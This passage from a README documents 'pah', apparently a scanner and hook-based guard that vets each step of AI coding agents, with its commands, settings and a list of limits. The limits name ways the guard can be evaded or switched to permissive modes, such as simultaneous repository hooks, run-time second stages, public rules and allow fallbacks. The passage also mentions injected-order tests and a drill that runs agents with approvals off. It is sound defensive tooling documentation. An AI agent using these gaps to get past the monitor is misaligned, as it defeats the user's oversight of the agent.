| `pah install [agents...] [--all] [--skills] [--mcp] [--yes]` | Hooks for `claude-code codex gemini antigravity cursor copilot devin kiro cline` (default: the ones found), the five skills, the MCP server; shows the changes and asks at a terminal, `--yes` writes them at once. A settings file that cannot be read or written is named and left as it is, the others are done, and the exit code is 1 |
| `pah uninstall [agents...] [--yes]` | Takes out again what `pah install`, `pah gate install` and `pah protect --install` put in, in every agent or in the ones you name; shows the changes unless `--yes`, and says how to remove the program itself. Exit code 1 as with `pah install` |
| `pah live [--stops] [--bell] [--json]` | Each step of every agent on this computer, before it runs, with the guard's answer |
| `pah session list \| show ID [--all] [--open] [--html FILE] \| clear` | What agents did, step by step, why a step was stopped or asked about, and whether something else cut or deleted a record (`show latest` for the newest session; the first letters of an ID are enough) |
| `pah hook pre\|post --agent <name>` | The hook entry points agents call (read their JSON on stdin) |
| `pah mcp` | MCP server over stdio |
| `pah rules [--markdown]` | Every rule ([docs/rules.md](rules.md)) |
| `pah completion [powershell \| bash \| zsh \| fish]` | What the Tab key needs in that shell; alone, how to set it up |

Keys for `--deep` come from `ANTHROPIC_API_KEY`, `OPENAI_API_KEY` or `META_API_KEY` and go only to that provider.
`PAH_LANG` (`en`, `ko`) sets the language; `PAH_ONLINE=1` turns on the online checks in the guard; `PAH_HOME` moves its state (default `~/.personal-anti-hack`);
`PAH_BEHAVIOR=0` and `PAH_OUTPUT_SCAN=0` turn off the session rules and the output checks. `PAH_ON_ERROR` is the
guard's answer when it cannot check a step: `ask` (the default), `deny` or `allow`. `PAH_KNOWN_BAD=0` turns off the
list of known malicious releases.

## Limits

- It is a static scanner. A second stage fetched at run time is caught by the shape of the fetch, the decode or the
  send, not by running it. It is not a sandbox; keep your agent's approvals and sandbox on.
- The session rules see the steps an agent takes through its hooks, not what a program does after it starts. There is
  no kernel driver, so a rootkit such as IronWorm's hides from it; agents without read or output hooks give the rules
  less to work with ([threat model](threat-model.md)).
- The rules are public, so attackers can test against them, as with every open scanner. Report a bypass through a
  [security advisory](https://github.com/ji-hun-git/agent-white-hat/security/advisories/new), ideally as an inert
  TrapRepo case.
- Benign repositories that ship agent hooks or folder-open tasks will be questioned on purpose: those run with your
  permissions.
- A repository's own session-start hooks run at the same moment as the guard's. Scan unfamiliar repositories before
  you open an agent in them (`pah scan <url>` clones into a temporary folder and deletes it).
- Codex, Gemini CLI, Devin, Kiro and Cline hooks cannot ask you, so the guard's questions become blocks there
  (`PAH_ASK_FALLBACK=allow` changes that). OpenClaw, opencode and Amp take plugins rather than command hooks; use the
  MCP server and skills with them.
- The antivirus check uses the engine you have; with none installed it says so instead of passing.
- The list of known malicious releases is as recent as the release that shipped it (its date is in
  `pah/data/compromised.json`); `--online` asks OSV about newer ones.
- Scanning this repository gives WARN with eleven findings, none of them high. Three are `bench/live_drill.py`, which
  starts Claude Code and Codex with approvals off, as that drill tests (in a throwaway home folder, against inert
  repositories); six are lines of the scanner, which spell out an attack to recognize it or act differently in CI; two are
  tests that hand injected orders to the checks. The trap corpus and the red team's samples live in `fixtures` folders and
  are recognized as data.
